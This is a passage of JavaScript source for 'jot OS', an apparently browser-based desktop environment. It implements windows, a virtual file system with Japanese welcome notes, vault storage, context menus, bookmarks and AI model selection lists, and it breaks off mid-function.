// Phase 4.15C: Original jot OS Desktop Environment
// Signature Command-Rail + Bottom Status-Strip OS design (non-macOS), zero .jots surface jargon,
// right-click context menus, live GainNode volume mixer, graphical Resource Monitor, 30+ command
// interactive Terminal (history/Tab/pipes), Browser<->Local PC drag-drop/import/export/clipboard,
// AI Auto-Discovery Hub, and live Hardware & Interface Recognition.
'use strict';

(() => {
  const $ = id => typeof document !== 'undefined' ? document.getElementById(id) : null;
  const enc = new TextEncoder(), dec = new TextDecoder();
  const sys = () => window.jotOsSys;

  const DCMD = {
    NOOP: 0, BOOT: 1, SLOT_SET: 2, TICK: 3, IPC_GRANT: 4, IPC_SEND: 5,
    IPC_REVOKE: 6, IPC_FORGE: 7, VAULT_SEAL: 8, VAULT_VERIFY: 9, ESC_CLEAR: 10,
  };
  const DW = {
    digest: 0, booted: 1, ticks: 2, switches: 3, activeSlots: 4, focused: 5,
    totalExecUs: 6, frameBudget: 7, ipcDelivered: 10, ipcRevoked: 11, ipcRefused: 12, pmmInUse: 13,
    logLines: 20, escActive: 30, escSlot: 31, escCount: 32, sys2Swaps: 33,
    vaultHash64: 40, vaultSeals: 41, vaultOk: 42, vaultBad: 43,
    slotBase: 64, slotStride: 16, ipcBase: 160, ipcStride: 8, telemetry: 256,
  };
  const REGIME_NAMES = ['Balanced', 'IPC Burst', 'Reject Storm', 'Sparse', 'Dense Burst', 'Sched Load'];
  const THEMES = ['obsidian', 'ember', 'slate', 'deepsea'];
  const VAULT_LS_KEY = 'jot_os_vault_v1';
  const VAULT_IDB_NAME = 'jot_os_vault_db';
  const VAULT_IDB_STORE = 'snapshots';

  const WASM_BUILTIN = [
    { id: 'starfighter', label: 'Starfighter HD', icon: '▲', path: 'apps/app_os_starfighter.jots', w: 668, h: 438, bgAudio: false, desc: '640×360 16:9 3D space shooter (Keyboard / Mouse / Gamepad + 44.1 kHz SFX)' },
    { id: 'music',       label: 'Music Player',   icon: '♫', path: 'apps/app_os_music.jots',       w: 344, h: 404, bgAudio: true,  desc: '3-track synthesizer music player with live visualizer' },
    { id: 'breakout',    label: 'Breakout',       icon: '▣', path: 'apps/app_os_breakout.jots',    w: 344, h: 404, bgAudio: false, desc: 'Retro arcade game (Arrow keys / A-D / Mouse / Gamepad)' },
    { id: 'synth',       label: 'Wave Synth',     icon: '∿', path: 'apps/app_os_synth.jots',       w: 344, h: 404, bgAudio: false, desc: 'Live keyboard instrument (Keys 1-8 / Mouse)' },
    { id: 'calc',        label: 'Calculator',     icon: '⊞', path: 'apps/app_os_calc.jots',        w: 320, h: 384, bgAudio: false, desc: 'Fast verified calculator (Keys 0-9 / Mouse)' },
  ];

  // Everyday human-facing OS apps (Linux-style minimal core; games & extras are installed via Packages / AI)
  const NATIVE_APPS = [
    { id: 'browser',  label: 'Browser',          icon: '🌐', w: 920, h: 610, desc: 'Fast Wasm-shielded web browser (zero-script reader + sandboxed live web)' },
    { id: 'files',    label: 'Files',            icon: '◫', w: 600, h: 420, desc: 'Manage workspace files & sync with your local PC' },
    { id: 'notes',    label: 'Notes',            icon: '▤', w: 540, h: 410, desc: 'Write notes & copy/paste with local clipboard' },
    { id: 'terminal', label: 'Terminal',         icon: '>_', w: 640, h: 410, desc: 'Rich OS shell (30+ commands, Tab complete, pipes, AI)' },
    { id: 'ai',       label: 'AI Assistant',     icon: '✦', w: 700, h: 570, desc: 'Natural AI chat, verified app builder & AI engine hub' },
    { id: 'packages', label: 'Apps',             icon: '⊞', w: 700, h: 570, desc: 'Install, launch, upgrade & remove verified apps' },
    { id: 'monitor',  label: 'Resource Monitor', icon: '◈', w: 720, h: 520, desc: 'Live CPU/frame charts, memory blocks, security & tuning' },
    { id: 'devices',  label: 'Devices & I/O',    icon: '⏣', w: 600, h: 460, desc: 'Live CPU, GPU, audio, input, gamepad & local PC link' },
  ];

  function defaultVfs() {
    return {
      '/home/Documents/Welcome.txt': [
        'jot OS へようこそ',
        '=================',
        'ブラウザ上で動作する、自律最適化・ゼロトラスト安全保証付きデスクトップ OS です。',
        '',
        '主な操作ヒント:',
        '  • デスクトップやファイルのどこでも「右クリック」でメニューを開けます',
        '  • 画面右下のスピーカーから音量スライダー＆ミュート調整ができます',
        '  • 実際の PC からファイルをデスクトップへドラッグ＆ドロップして取り込めます',
        '  • AI Hub (✦) でこの PC にある既存 AI（Claude / Codex / Gemini / Ollama）を自動認識＆連携できます',
        '  • Resource Monitor (◈) でリアルタイム負荷グラフ・メモリ・改ざん防御テストを確認できます',
        '  • Devices & I/O (⏣) で GPU・CPU・オーディオ・ゲームパッド・ローカル連携状態を認識できます',
        '  • Terminal (>_) で help / ls / ps / top / devices / ai scan / ai ask / vol / theme / neofetch 等が使えます',
      ].join('\n'),
      '/home/Documents/Memo.md': [
        '# 作業メモ',
        '- [x] Music Player (♫) を流しながら作業する（右下で音量調整）',
        '- [ ] Browser (🌐) で Wasm Shield ブラウジングを試す',
        '- [ ] AI Hub (✦) で利用可能な AI をスキャンして連携する',
        '- [ ] デスクトップ右クリックでテーマ切替やウィンドウ整列を試す',
      ].join('\n'),
      '/home/Documents/demo.html': [
        '<!doctype html><html><head><title>Local jot OS Page</title></head><body>',
        '<h1>jot OS Local Web Preview</h1>',
        '<p>This HTML file lives inside your SHA-256 verified <b>/home</b> VFS.</p>',
        '<script>window.__xss = "blocked by jot_browser_shield.wasm";</script>',
        '<ul><li>Zero-alloc O(N) Wasm sanitization</li><li>Runs 100% offline &amp; on GitHub Pages</li></ul>',
        '</body></html>',
      ].join('\n'),
    };
  }

  // ---- Core Runtime State --------------------------------------------------------------------------------------
  const bootTimeMs = Date.now();
  let dk = null;
  let askFn = null;
  let initialized = false;
  let deskActive = false;
  let currentTheme = 'obsidian';
  let focusedSlot = 0;
  let keysMask = 0n;
  let rafId = 0;
  let lastFrameMs = 0;
  let deskFps = 60, deskFrames = 0, deskFpsSince = 0;
  let deskDropped = 0;
  let sys1Timer = null;
  let clockTimer = null;
  let lastLogCount = 0;
  let lastVaultInfo = { verified: false, sha256: '', savedAt: 0, apps: 0, elites: 0 };
  let appLibrary = new Map();
  let builtinSourceCache = new Map();
  let vfs = defaultVfs();
  let vfsCwd = '/home/Documents';
  let activeNotePath = '/home/Documents/Welcome.txt';
  let termCwd = '/home';
  let termHistory = [];
  let termHistIdx = 0;
  let lastAiScan = { relayOk: false, latencyMs: 0, discovered: [] };
  let activeAiChoice = { provider: 'ollama', model: '', submodel: '', effort: '' };
  let aiCallInFlight = false;
  let activeAiAbort = null;
  let activeAiUserMsgId = 0;
  let aiActiveTab = 'chat'; // 'chat' | 'packages' | 'engines'
  let chatHistory = []; // { id, role: 'user'|'assistant'|'build', text, ts, typing?, label?, action? }
  let chatMsgSeq = 0;
  let installedPkgIds = new Set(['music', 'starfighter']); // Minimal base + Music & HD 3D Starfighter showcase; users install more via Packages / AI
  let recentlyInstalledId = '';
  let lastHwProbe = null;
  let webShield = null;
  let browserTabs = [];
  let activeBrowserTabId = 0;
  let browserTabSeq = 0;
  let ytHistory = []; // { id, title, author, ts }
  let ytSaved = [];   // { id, title, author }
  let browserBookmarks = [
    { title: 'Home', url: 'jot://home' },
    { title: 'YouTube', url: 'https://www.youtube.com' },
    { title: 'Wikipedia', url: 'https://ja.wikipedia.org/wiki/WebAssembly' },
    { title: 'GitHub', url: 'https://github.com/WebAssembly/spec' },
    { title: 'Hacker News', url: 'https://news.ycombinator.com' },
    { title: 'OpenStreetMap', url: 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', mode: 'live' },
    { title: 'Local HTML', url: 'jot://vfs/home/Documents/demo.html' },
    { title: 'Shield Lab', url: 'jot://shield' },
  ];

  const AI_SUBMODELS = {
    'cli:claude': [
      { v: '', label: 'Default (Claude CLI)' },
      { v: 'claude-opus-5-6', label: 'Claude Opus 5.6' },
      { v: 'claude-sonnet-5-6', label: 'Claude Sonnet 5.6' },
      { v: 'claude-fable-5-2', label: 'Claude Fable 5.2' },
      { v: 'claude-opus-5-5', label: 'Claude Opus 5.5' },
      { v: 'claude-sonnet-5-5', label: 'Claude Sonnet 5.5' },
      { v: 'claude-haiku-5-5', label: 'Claude Haiku 5.5' },
    ],
    'cli:codex': [
      { v: '', label: 'Default (Codex CLI)' },
      { v: 'gpt-6.3-astra', label: 'GPT-6.3 Astra' },
      { v: 'gpt-6.2-astra', label: 'GPT-6.2 Astra' },
      { v: 'gpt-6.2-sol', label: 'GPT-6.2 Sol' },
      { v: 'gpt-6.1-terra', label: 'GPT-6.1 Terra' },
      { v: 'gpt-6.1-sol', label: 'GPT-6.1 Sol' },
      { v: 'gpt-6-astra', label: 'GPT-6 Astra' },
      { v: 'gpt-6-sol', label: 'GPT-6 Sol' },
      { v: 'gpt-6-luna', label: 'GPT-6 Luna' },
      { v: 'gpt-5.6-sol', label: 'GPT-5.6 Sol' },
      { v: 'gpt-5.6-terra', label: 'GPT-5.6 Terra' },
      { v: 'gpt-5.6-luna', label: 'GPT-5.6 Luna' },
    ],
    'cli:gemini': [
      { v: '', label: 'Default (Gemini CLI)' },
      { v: 'auto', label: 'Auto (Gemini 3.1 Pro / 3.8 Flash)' },
      { v: 'gemini-3.1-pro-preview', label: 'Gemini 3.1 Pro Preview' },
      { v: 'gemini-3.8-flash', label: 'Gemini 3.8 Flash' },
      { v: 'gemini-3.5-flash-lite', label: 'Gemini 3.5 Flash-Lite' },
      { v: 'gemini-3-flash-preview', label: 'Gemini 3 Flash Preview' },
      { v: 'gemini-2.5-pro', label: 'Gemini 2.5 Pro' },
    ],
    gemini: [
      { v: 'gemini-3.1-pro-preview', label: 'Gemini 3.1 Pro Preview' },
      { v: 'gemini-3.8-flash', label: 'Gemini 3.8 Flash' },
      { v: 'gemini-3.5-flash-lite', label: 'Gemini 3.5 Flash-Lite' },
      { v: 'gemini-3-flash-preview', label: 'Gemini 3 Flash Preview' },
      { v: 'gemini-2.5-pro', label: 'Gemini 2.5 Pro' },
    ],
    openai: [
      { v: 'gpt-6.3-astra', label: 'GPT-6.3 Astra' },
      { v: 'gpt-6.2-astra', label: 'GPT-6.2 Astra' },
      { v: 'gpt-6.2-sol', label: 'GPT-6.2 Sol' },
      { v: 'gpt-6.1-sol', label: 'GPT-6.1 Sol' },
      { v: 'gpt-6-sol', label: 'GPT-6 Sol' },
      { v: 'gpt-5.6-sol', label: 'GPT-5.6 Sol' },
    ],
    anthropic: [
      { v: 'claude-opus-5-6', label: 'Claude Opus 5.6' },
      { v: 'claude-sonnet-5-6', label: 'Claude Sonnet 5.6' },
      { v: 'claude-fable-5-2', label: 'Claude Fable 5.2' },
      { v: 'claude-opus-5-5', label: 'Claude Opus 5.5' },
      { v: 'claude-sonnet-5-5', label: 'Claude Sonnet 5.5' },
      { v: 'claude-haiku-5-5', label: 'Claude Haiku 5.5' },
    ],
  };
  const AI_EFFORTS = {
    'cli:claude': [
      { v: '', label: 'Default' },
      { v: 'low', label: 'Low' },
      { v: 'medium', label: 'Medium' },
      { v: 'high', label: 'High' },
      { v: 'max', label: 'Max' },
    ],
    'cli:codex': [
      { v: '', label: 'Default' },
      { v: 'low', label: 'Low' },
      { v: 'medium', label: 'Medium' },
      { v: 'high', label: 'High' },
      { v: 'xhigh', label: 'Extra High (xhigh)' },
    ],
    'cli:gemini': [{ v: '', label: 'Default' }],
    default: [{ v: '', label: 'Default' }],
  };

  // Rolling 90-sample resource telemetry for Resource Monitor live graphs
  const resHistory = []; // { frameMs, totalUs, fps, pmm, audioPeak }

  const windows = new Map();
  let topZ = 20;
  let focusedWinId = '';

  const slots = [0, 1, 2, 3].map(idx => ({
    idx, state: 0, prio: 3 - idx, budgetUs: 4000,
    appId: '', unit: '', label: 'Empty', icon: '◇', bgAudio: false,
    source: '', abiVer: 2, w: 256, h: 256,
    mod: null, inst: null, fn: null,
    stPtr: 0, fbPtr: 0, auPtr: 0,
    fbU8: null, stU8: null, auI32: null, img: null, ctx: null,
    tick: 0n, execUs: 0, wcet: 0, certDigest: '', lastRet: 0n,
    paramA: 96n, paramB: 128n,
    mouse: { x: 128, y: 128, down: 0 },
    loading: false, winId: '',
  }));

  const ipcRoutes = [
    { ep: 0, active: false, src: 0, dst: 1, token: 0n, lastVal: 0n, count: 0 },
    { ep: 1, active: false, src: 2, dst: 3, token: 0n, lastVal: 0n, count: 0 },
  ];

  // ---- Pure-.jots jot_os_desk.wasm Attachment ------------------------------------------------------------------
  function attachDeskKernel(inst) {
    const x = inst.exports;
    const ptr = n => x['region.' + n].value;
    const deskV = new BigUint64Array(x.memory.buffer, Number(ptr('Desk')), 1024);
    const pmmV = new BigUint64Array(x.memory.buffer, Number(ptr('Pmm')), 4);
    const memV = new Uint8Array(x.memory.buffer, Number(ptr('Mem')), 262144);
    dk = {
      call: (cmd, a0 = 0, a1 = 0, a2 = 0) => BigInt.asUintN(64, x.jot_entry(
        BigInt(cmd), BigInt(a0), BigInt(a1), BigInt(a2),
        ptr('Sched'), ptr('Caps'), ptr('Ipc'), ptr('Pmm'), ptr('Frames'), ptr('Desk'), ptr('Mem')
      )),
      word: i => deskV[i],
      num: i => Number(deskV[i]),
      pmmBitmap: () => pmmV[0],
      writeVaultPayload: bytes => {
        const n = Math.min(bytes.length, 131072);
        memV.set(bytes.subarray(0, n), 0);
        return n;
      },
      readSha256Hex: () => Array.from(memV.subarray(131072, 131072 + 32), b => b.toString(16).padStart(2, '0')).join(''),
      writeSha256Hex: hexStr => {
        const clean = String(hexStr || '').trim().toLowerCase();
        if (!/^[0-9a-f]{64}$/.test(clean)) return false;
        for (let i = 0; i < 32; i++) memV[131072 + i] = parseInt(clean.slice(i * 2, i * 2 + 2), 16);
        return true;
      },
      readLog: () => {
        const total = Number(deskV[DW.logLines]);
        const count = Math.min(total, 128);
        const lines = [];
        for (let i = total - count; i < total; i++) {
          const at = 196608 + (i & 127) * 128;
          let end = at;
          while (end < at + 128 && memV[end] !== 0) end++;
          if (end > at) lines.push(dec.decode(memV.subarray(at, end)));
        }
        return { total, lines };
      },
    };
  }

  // ---- IndexedDB + localStorage Vault Storage ------------------------------------------------------------------
  function openVaultDb() {
    return new Promise((resolve, reject) => {
      if (typeof indexedDB === 'undefined') return reject(new Error('no indexedDB'));
      const req = indexedDB.open(VAULT_IDB_NAME, 1);
      req.onupgradeneeded = () => {
        const db = req.result;
        if (!db.objectStoreNames.contains(VAULT_IDB_STORE)) db.createObjectStore(VAULT_IDB_STORE);
      };
      req.onsuccess = () => resolve(req.result);
      req.onerror = () => reject(req.error || new Error('idb error'));
    });
  }

  async function storagePutVault(record) {
    try { localStorage.setItem(VAULT_LS_KEY, JSON.stringify(record)); } catch {}
    try {
      const db = await openVaultDb();
      await new Promise((res, rej) => {
        const tx = db.transaction(VAULT_IDB_STORE, 'readwrite');
        tx.objectStore(VAULT_IDB_STORE).put(record, 'latest');
        tx.oncomplete = res; tx.onerror = () => rej(tx.error);
      });
      db.close();
    } catch {}
  }

  async function storageGetVault() {
    try {
      const db = await openVaultDb();
      const rec = await new Promise((res, rej) => {
        const tx = db.transaction(VAULT_IDB_STORE, 'readonly');
        const r = tx.objectStore(VAULT_IDB_STORE).get('latest');
        r.onsuccess = () => res(r.result || null); r.onerror = () => rej(r.error);
      });
      db.close();
      if (rec && typeof rec.payload === 'string' && typeof rec.sha256 === 'string') return rec;
    } catch {}
    try {
      const raw = localStorage.getItem(VAULT_LS_KEY);
      if (raw) {
        const p = JSON.parse(raw);
        if (p && typeof p.payload === 'string' && typeof p.sha256 === 'string') return p;
      }
    } catch {}
    return null;
  }

  async function storageClearVault() {
    try { localStorage.removeItem(VAULT_LS_KEY); } catch {}
    try {
      const db = await openVaultDb();
      await new Promise(res => {
        const tx = db.transaction(VAULT_IDB_STORE, 'readwrite');
        tx.objectStore(VAULT_IDB_STORE).delete('latest');
        tx.oncomplete = res; tx.onerror = res;
      });
      db.close();
    } catch {}
  }

  // ---- Persistent Virtual File System (/home/...) --------------------------------------------------------------
  function normPath(p, cwd = '/home') {
    let raw = String(p || '').trim();
    if (!raw) return cwd;
    if (!raw.startsWith('/')) raw = cwd.replace(/\/+$/, '') + '/' + raw;
    const parts = [];
    for (const seg of raw.split('/')) {
      if (!seg || seg === '.') continue;
      if (seg === '..') parts.pop();
      else parts.push(seg);
    }
    return '/' + parts.join('/');
  }

  const customDirs = new Set(['/home', '/home/Documents', '/home/Downloads', '/home/Apps']);

  function vfsDirs() {
    const set = new Set(customDirs);
    for (const k of Object.keys(vfs)) {
      const parts = k.split('/').filter(Boolean);
      let cur = '';
      for (let i = 0; i < parts.length - 1; i++) { cur += '/' + parts[i]; set.add(cur); }
    }
    return Array.from(set).sort();
  }

  function vfsMkdir(dir) {
    const np = normPath(dir, '/home');
    customDirs.add(np);
    renderFilesWindow();
    return np;
  }

  function vfsList(dir) {
    const base = normPath(dir || '/home', '/home').replace(/\/+$/, '') || '/';
    const prefix = base === '/' ? '/' : base + '/';
    const dirs = new Set();
    const files = [];
    for (const d of vfsDirs()) {
      if (d.startsWith(prefix)) {
        const rest = d.slice(prefix.length);
        if (rest && !rest.includes('/')) dirs.add(rest);
      }
    }
    for (const k of Object.keys(vfs).sort()) {
      if (k.startsWith(prefix)) {
        const rest = k.slice(prefix.length);
        if (rest && !rest.includes('/')) files.push({ name: rest, path: k, bytes: vfs[k].length });
      }
    }
    return { dir: base, dirs: Array.from(dirs).sort(), files };
  }

  function vfsRead(p) {
    const np = normPath(p, '/home');
    return Object.prototype.hasOwnProperty.call(vfs, np) ? vfs[np] : null;
  }

  function vfsWrite(p, content) {
    const np = normPath(p, '/home');
    vfs[np] = String(content ?? '');
    renderFilesWindow();
    return np;
  }

  function vfsDelete(p) {
    const np = normPath(p, '/home');
    if (Object.prototype.hasOwnProperty.call(vfs, np)) {
      delete vfs[np];
      renderFilesWindow();
      return true;
    }
    return false;
  }

  // ---- Notification Toast & Theme Control ----------------------------------------------------------------------
  let notifyTimer = 0;
  function notify(msg, cls = '') {
    const el = $('os-toast');
    if (el) {
      el.textContent = msg;
      el.className = 'os-toast show ' + cls;
      clearTimeout(notifyTimer);
      notifyTimer = setTimeout(() => { el.className = 'os-toast ' + cls; }, cls === 'bad' ? 5000 : 3200);
    }
    const st = $('desk-status');
    if (st) { st.textContent = msg; st.className = 'desk-banner-msg ' + cls; }
  }

  function setTheme(name) {
    const t = THEMES.includes(name) ? name : 'obsidian';
    currentTheme = t;
    const root = $('view-desk');
    if (root) root.dataset.theme = t;
    return t;
  }

  // ---- Right-Click Context Menu Engine -------------------------------------------------------------------------
  function hideContextMenu() {
    const m = $('os-ctx');
    if (m) m.hidden = true;
  }

  function showContextMenu(x, y, items) {
    const m = $('os-ctx');
    if (!m || !items.length) return;
    m.replaceChildren(...items.map(it => {
      if (it.sep) return document.createElement('hr');
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'ctx-item' + (it.danger ? ' danger' : '');
      b.innerHTML = '<span>' + (it.icon || '') + ' ' + it.label + '</span>' + (it.hint ? '<kbd>' + it.hint + '</kbd>' : '');
      b.onclick = e => { e.stopPropagation(); hideContextMenu(); if (it.action) it.action(); };
      return b;
    }));
    m.hidden = false;
    const mw = m.offsetWidth || 220, mh = m.offsetHeight || 240;
    const left = Math.max(8, Math.min(window.innerWidth - mw - 8, x));
    const top = Math.max(8, Math.min(window.innerHeight - mh - 46, y));
    m.style.left = left + 'px';
    m.style.top = top + 'px';
  }

  function desktopContextItems() {
    return [
      { icon: '▤', label: 'New Note', action: () => { const p = vfsWrite('/home/Documents/Note_' + (Object.keys(vfs).length + 1) + '.txt', ''); openNotesWindow(p); } },
      { icon: '◫', label: 'New Folder', action: () => { vfsMkdir(vfsCwd + '/Folder_' + (vfsDirs().length + 1)); openFilesWindow(); } },
      { icon: '↓', label: 'Import File from Local PC…', action: () => importLocalFilesToVfs(vfsCwd) },
      { sep: true },
      { icon: '>_', label: 'Open Terminal', hint: 'Shell', action: () => openApp('terminal') },
      { icon: '✦', label: 'AI Hub · Scan & Create App', action: () => openApp('ai') },
      { icon: '◈', label: 'Resource Monitor', action: () => openApp('monitor') },
      { icon: '⏣', label: 'Devices & Interfaces', action: () => openApp('devices') },
      { sep: true },
      { icon: '⊞', label: 'Arrange Windows (Grid)', action: () => arrangeWindows('grid') },
      { icon: '❐', label: 'Cascade Windows', action: () => arrangeWindows('cascade') },
      { icon: '◐', label: 'Next Theme (' + currentTheme + ')', action: () => { const next = THEMES[(THEMES.indexOf(currentTheme) + 1) % THEMES.length]; setTheme(next); notify('Theme: ' + next, 'ok'); } },
      { sep: true },
      { icon: '🔒', label: 'Seal & Save Workspace', action: () => saveVault(false) },
    ];
  }

  function importLocalFilesToVfs(targetDir = '/home/Documents') {
    if (!sys()) return;
    sys().pickLocalFiles(async files => {
      if (!files.length) return;
      for (const f of files) vfsWrite(normPath(f.name, targetDir), f.text);
      await saveVault(true);
      notify('Imported ' + files.length + ' file(s) from Local PC into ' + targetDir, 'ok');
    });
  }

  // ---- Original Geometric Window Manager (Drag, Resize, Snap, Tile, Cascade, Minimize/Max/Close) ---------------
  function arrangeWindows(mode = 'grid') {
    const stage = $('os-stage');
    if (!stage) return;
    const vis = Array.from(windows.values()).filter(w => !w.minimized);
    if (!vis.length) return;
    const sw = Math.max(700, stage.clientWidth - 20);
    const sh = Math.max(460, stage.clientHeight - 20);
    if (mode === 'cascade') {
      vis.forEach((w, i) => {
        w.maximized = false;
        w.x = 18 + i * 32; w.y = 14 + i * 28;
        w.el.style.left = w.x + 'px'; w.el.style.top = w.y + 'px';
        focusWindow(w.id);
      });
      return;
    }
    const cols = vis.length <= 1 ? 1 : (vis.length <= 4 ? 2 : 3);
    const rows = Math.ceil(vis.length / cols);
    const cw = Math.floor((sw - (cols + 1) * 10) / cols);
    const ch = Math.floor((sh - (rows + 1) * 10) / rows);
    vis.forEach((w, i) => {
      const c = i % cols, r = Math.floor(i / cols);
      w.maximized = false;
      w.x = 10 + c * (cw + 10);
      w.y = 10 + r * (ch + 10);
      w.w = Math.max(280, cw);
      w.h = Math.max(220, ch);
      w.el.style.left = w.x + 'px'; w.el.style.top = w.y + 'px';
      w.el.style.width = w.w + 'px'; w.el.style.height = w.h + 'px';
    });
  }

  function snapWindow(winId, side) {
    const win = windows.get(winId), stage = $('os-stage');
    if (!win || !stage) return;
    const sw = stage.clientWidth || 1200, sh = stage.clientHeight || 700;
    win.maximized = false;
    win.y = 8;
    win.h = Math.max(260, sh - 16);
    win.w = Math.max(300, Math.floor((sw - 24) / 2));
    win.x = side === 'right' ? Math.floor(sw / 2) + 4 : 8;
    win.el.style.left = win.x + 'px'; win.el.style.top = win.y + 'px';
    win.el.style.width = win.w + 'px'; win.el.style.height = win.h + 'px';
    focusWindow(winId);
  }

  function createOrFocusWindow(opts) {
    const existing = windows.get(opts.id);
    if (existing) {
      existing.minimized = false;
      existing.el.hidden = false;
      focusWindow(opts.id);
      renderTaskStrip();
      return existing;
    }
    const stage = $('os-stage');
    if (!stage) return null;
    const sw = Math.max(760, stage.clientWidth || 1180);
    const sh = Math.max(480, stage.clientHeight || 680);
    const cascade = (windows.size % 6) * 26;
    const w = Math.min(opts.w || 420, sw - 24);
    const h = Math.min(opts.h || 400, sh - 24);
    const x = typeof opts.x === 'number' ? opts.x : Math.min(sw - w - 12, 24 + cascade);
    const y = typeof opts.y === 'number' ? opts.y : Math.min(sh - h - 12, 16 + cascade);

    const el = document.createElement('section');
    el.className = 'jot-win' + (opts.kind === 'wasm' ? ' wasm-win' : '');
    el.id = 'os-win-' + opts.id;
    el.style.left = x + 'px'; el.style.top = y + 'px';
    el.style.width = w + 'px'; el.style.height = h + 'px';
    el.style.zIndex = String(++topZ);

    const safeTag = opts.kind === 'wasm'
      ? '<button type="button" class="win-safe-tag" title="Mathematically verified safe & crash-proof. Click to auto-optimize with AI.">🔒 Proven Safe</button>'
      : '';

    el.innerHTML =
      '<div class="jot-win-bar">' +
        '<div class="jot-win-id"><span class="win-glyph">' + (opts.icon || '◇') + '</span><b class="win-name"></b>' + safeTag + '</div>' +
        '<div class="jot-win-ctrls">' +
          '<button type="button" class="wc" data-w="min" title="Minimize">−</button>' +
          '<button type="button" class="wc" data-w="max" title="Maximize / Restore">▢</button>' +
          '<button type="button" class="wc wc-x" data-w="close" title="Close">×</button>' +
        '</div>' +
      '</div>' +
      '<div class="jot-win-body"></div>' +
      '<div class="jot-win-edge e-r" data-edge="r" aria-hidden="true"></div>' +
      '<div class="jot-win-edge e-l" data-edge="l" aria-hidden="true"></div>' +
      '<div class="jot-win-edge e-b" data-edge="b" aria-hidden="true"></div>' +
      '<div class="jot-win-edge e-bl" data-edge="bl" aria-hidden="true"></div>' +
      '<div class="jot-win-resize" data-edge="br" aria-hidden="true"></div>';

    el.querySelector('.win-name').textContent = opts.title || opts.id;
    stage.appendChild(el);

    const win = {
      id: opts.id, appId: opts.appId || opts.id, kind: opts.kind || 'native',
      slotIdx: typeof opts.slotIdx === 'number' ? opts.slotIdx : -1,
      title: opts.title || opts.id, icon: opts.icon || '◇',
      x, y, w, h, z: topZ, minimized: false, maximized: false, prevRect: null,
      el, bodyEl: el.querySelector('.jot-win-body'),
    };
    windows.set(win.id, win);

    el.onpointerdown = () => focusWindow(win.id);
    el.querySelector('[data-w="close"]').onclick = e => { e.stopPropagation(); closeWindow(win.id); };
    el.querySelector('[data-w="min"]').onclick = e => { e.stopPropagation(); minimizeWindow(win.id); };
    el.querySelector('[data-w="max"]').onclick = e => { e.stopPropagation(); toggleMaximizeWindow(win.id); };
    const safeBtn = el.querySelector('.win-safe-tag');
    if (safeBtn) safeBtn.onclick = e => { e.stopPropagation(); if (win.slotIdx >= 0) optimizeSlotWithAi(win.slotIdx); };

    const bar = el.querySelector('.jot-win-bar');
    bar.oncontextmenu = ev => {
      ev.preventDefault(); ev.stopPropagation();
      const items = [
        { icon: '◧', label: 'Snap Left', action: () => snapWindow(win.id, 'left') },
        { icon: '◨', label: 'Snap Right', action: () => snapWindow(win.id, 'right') },
        { icon: '▢', label: win.maximized ? 'Restore Size' : 'Maximize', action: () => toggleMaximizeWindow(win.id) },
        { icon: '−', label: 'Minimize', action: () => minimizeWindow(win.id) },
      ];
      if (win.kind === 'wasm' && win.slotIdx >= 0) {
        items.push({ sep: true }, { icon: '⚡', label: 'Auto-Optimize with AI', action: () => optimizeSlotWithAi(win.slotIdx) });
      }
      items.push({ sep: true }, { icon: '×', label: 'Close Window', danger: true, action: () => closeWindow(win.id) });
      showContextMenu(ev.clientX, ev.clientY, items);
    };
    bar.onpointerdown = ev => {
      if (ev.button !== 0 || ev.target.closest('button, select, input')) return;
      ev.preventDefault();
      focusWindow(win.id);
      if (win.maximized) return;
      document.body.classList.add('os-dragging');
      try { bar.setPointerCapture(ev.pointerId); } catch {}
      const sx = ev.clientX, sy = ev.clientY, ox = win.x, oy = win.y;
      const onMove = mv => {
        const sw2 = stage.clientWidth || 1180, sh2 = stage.clientHeight || 680;
        win.x = Math.max(-win.w + 90, Math.min(sw2 - 90, ox + (mv.clientX - sx)));
        win.y = Math.max(0, Math.min(sh2 - 44, oy + (mv.clientY - sy)));
        el.style.left = win.x + 'px'; el.style.top = win.y + 'px';
      };
      const onDone = () => {
        document.body.classList.remove('os-dragging');
        window.removeEventListener('pointermove', onMove);
        window.removeEventListener('pointerup', onDone);
        window.removeEventListener('pointercancel', onDone);
      };
      window.addEventListener('pointermove', onMove);
      window.addEventListener('pointerup', onDone);
      window.addEventListener('pointercancel', onDone);
    };
    bar.ondblclick = ev => { if (!ev.target.closest('button')) toggleMaximizeWindow(win.id); };

    const bindResizeHandle = handle => {
      const edge = handle.dataset.edge || 'br';
      handle.onpointerdown = ev => {
        if (ev.button !== 0) return;
        ev.preventDefault();
        ev.stopPropagation();
        focusWindow(win.id);
        if (win.maximized) return;
        document.body.classList.add('os-dragging');
        try { handle.setPointerCapture(ev.pointerId); } catch {}
        const rect = el.getBoundingClientRect();
        const sx = ev.clientX, sy = ev.clientY;
        const ox = win.x, ow = rect.width || win.w, oh = rect.height || win.h;
        const onMove = mv => {
          const dx = mv.clientX - sx, dy = mv.clientY - sy;
          if (edge === 'r' || edge === 'br') {
            win.w = Math.max(280, Math.round(ow + dx));
            el.style.width = win.w + 'px';
          }
          if (edge === 'l' || edge === 'bl') {
            const nw = Math.max(280, Math.round(ow - dx));
            win.x = Math.round(ox + (ow - nw));
            win.w = nw;
            el.style.left = win.x + 'px';
            el.style.width = win.w + 'px';
          }
          if (edge === 'b' || edge === 'br' || edge === 'bl') {
            win.h = Math.max(220, Math.round(oh + dy));
            el.style.height = win.h + 'px';
          }
        };
        const onDone = () => {
          document.body.classList.remove('os-dragging');
          window.removeEventListener('pointermove', onMove);
          window.removeEventListener('pointerup', onDone);
          window.removeEventListener('pointercancel', onDone);
        };
        window.addEventListener('pointermove', onMove);
        window.addEventListener('pointerup', onDone);
        window.addEventListener('pointercancel', onDone);
      };
    };
    el.querySelectorAll('.jot-win-resize, .jot-win-edge').forEach(bindResizeHandle);

    focusWindow(win.id);
    renderRail();
    renderTaskStrip();
    return win;
  }

  function focusWindow(winId) {
    const win = windows.get(winId);
    if (!win) return;
    focusedWinId = winId;
    win.z = ++topZ;
    win.el.style.zIndex = String(win.z);
    for (const w of windows.values()) w.el.classList.toggle('focused', w.id === winId);
    if (win.kind === 'wasm' && win.slotIdx >= 0) focusSlot(win.slotIdx);
    if (winId === 'terminal') setTimeout(() => { const inp = $('tm-in'); if (inp) inp.focus(); }, 0);
    renderTaskStrip();
  }

  function minimizeWindow(winId) {
    const win = windows.get(winId);
    if (!win) return;
    win.minimized = true;
    win.el.hidden = true;
    renderTaskStrip();
  }

  function toggleMaximizeWindow(winId) {
